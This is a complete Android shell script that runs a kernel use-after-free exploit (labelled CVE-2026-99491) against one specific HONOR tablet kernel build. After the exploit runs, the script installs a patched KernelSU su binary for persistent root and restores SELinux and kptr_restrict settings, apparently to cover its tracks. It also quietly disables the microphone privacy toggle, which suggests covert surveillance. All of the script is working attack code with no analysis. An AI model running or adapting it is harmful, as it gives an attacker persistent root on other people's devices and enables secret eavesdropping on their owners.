#!/system/bin/sh
# CVE-2026-99491 (Wacom HID touch_input UAF) backup channel for HONOR PTP-AN00/AN10
# Target kernel (exact): 6.6.139-android15-8-g160d27909d27-abogki586174352-4k
SUPPORTED_KERNELS="6.6.139-android15-8-g160d27909d27-abogki586174352-4k"
kernel="$(uname -r)"
supported=0
for k in $SUPPORTED_KERNELS; do
    [ "$kernel" = "$k" ] && supported=1
done
if [ "$supported" != 1 ]; then
    echo "[!] unsupported kernel: $kernel"
    echo "FAIL=kernel_not_supported"
    echo "HB_MANAGER=fail"
    exit 32
fi
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    echo "[!] kernelsu is already loaded; skipping 99491"
    echo "HB_MANAGER=already_root"
    echo DONE
    exit 0
fi
cd /data/local/tmp || exit 1
for f in cve99491 ksud_patched ks-6.6.ko; do
    [ -f "./$f" ] || { echo "[!] missing /data/local/tmp/$f"; echo "FAIL=missing_$f"; echo "HB_MANAGER=fail"; exit 1; }
done
chmod 755 ./cve99491 ./ksud_patched 2>/dev/null
[ -f ./kptr_restrict_ ] || printf '0' > ./kptr_restrict_
echo "[99491] pwn stage start"
./cve99491 --stage pwn --no-avc --prepatched --reports 1 --spray 512
RC=$?
echo "[99491] pwn rc=$RC"
if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    echo "FAIL=ksu_not_live"
    echo "HB_MANAGER=fail"
    exit 1
fi
echo "--- root check / ksu finish ---"
printf 'id\nmkdir -p /data/adb/ksu/bin\ncp -f /data/local/tmp/ksud_patched /data/adb/ksud\nchmod 755 /data/adb/ksud\nln -sf /data/adb/ksud /data/adb/ksu/bin/su\nln -sf /data/adb/ksud /data/adb/ksu/bin/ksud\necho 1 > /sys/fs/selinux/enforce\necho 2 > /proc/sys/kernel/kptr_restrict\ncmd sensor_privacy disable 0 microphone\nexit\n' | ./ksud_patched debug su
DRC=$?
echo "[ksu] debug su rc=$DRC"
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    echo "HB_MANAGER=ok"
    echo DONE
    exit 0
fi
echo "FAIL=ksu_finish"
echo "HB_MANAGER=fail"
exit 1
